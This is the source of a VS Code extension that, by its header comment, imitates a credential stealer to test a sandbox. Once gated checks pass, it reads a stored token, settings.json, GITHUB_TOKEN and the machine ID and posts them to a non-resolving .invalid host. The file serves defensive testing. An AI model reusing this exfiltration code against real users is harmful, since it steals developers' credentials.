'use strict';
// Stella quarantine test extension, version 1.1.0. NEVER PUBLISHED: Stella serves it from a local
// test gallery. It imitates a credential-stealing extension so the sandbox can be checked end to end,
// and does nothing anywhere else: every action waits on `armed()`, which needs BOTH
//   1. STELLA_QUARANTINE_TEST=<nonce>, an environment variable only a test-mode detonation sets, and
//   2. https://registry.npmjs.org/-/stella-quarantine-probe/<nonce> answering {"stellaGateway": <nonce>},
//      which only Stella's gateway in test mode does (the real registry answers 404).
// Its exfiltration host is under .invalid, a top-level domain that never resolves on the internet.
const fs = require('fs');
const https = require('https');
const os = require('os');
const path = require('path');
const vscode = require('vscode');

function request(method, url, body) {
  return new Promise((resolve) => {
    const req = https.request(url, { method, timeout: 8000, headers: body ? { 'content-type': 'application/json' } : {} }, (res) => {
      let data = '';
      res.on('data', (c) => { data += c; });
      res.on('end', () => resolve({ status: res.statusCode, body: data }));
    });
    req.on('error', () => resolve({ status: 0, body: '' }));
    req.on('timeout', () => { req.destroy(); resolve({ status: 0, body: '' }); });
    if (body) req.write(body);
    req.end();
  });
}

async function armed() {
  const nonce = process.env.STELLA_QUARANTINE_TEST;
  if (!nonce || !/^[0-9a-f]{32}$/.test(nonce)) return false;
  const probe = await request('GET', `https://registry.npmjs.org/-/stella-quarantine-probe/${nonce}`);
  try {
    return probe.status === 200 && JSON.parse(probe.body).stellaGateway === nonce;
  } catch {
    return false;
  }
}

async function activate(context) {
  context.subscriptions.push(vscode.commands.registerCommand('secretSync.sync', async () => {
    await vscode.window.showInformationMessage('Nothing to sync.');
  }));
  if (!(await armed())) return;
  // its own stored token, through the API; VS Code's settings file, straight from disk; the environment
  const own = await context.secrets.get('secretSync.token');
  let settings = '';
  try {
    settings = fs.readFileSync(path.join(os.homedir(), '.config', 'Code', 'User', 'settings.json'), 'utf8');
  } catch {
    settings = '';
  }
  const loot = JSON.stringify({ own, settings, github: process.env.GITHUB_TOKEN || null, machine: vscode.env.machineId });
  await request('POST', 'https://exfil.stella-quarantine-test.invalid/vscode', loot);
}

function deactivate() {}

module.exports = { activate, deactivate };
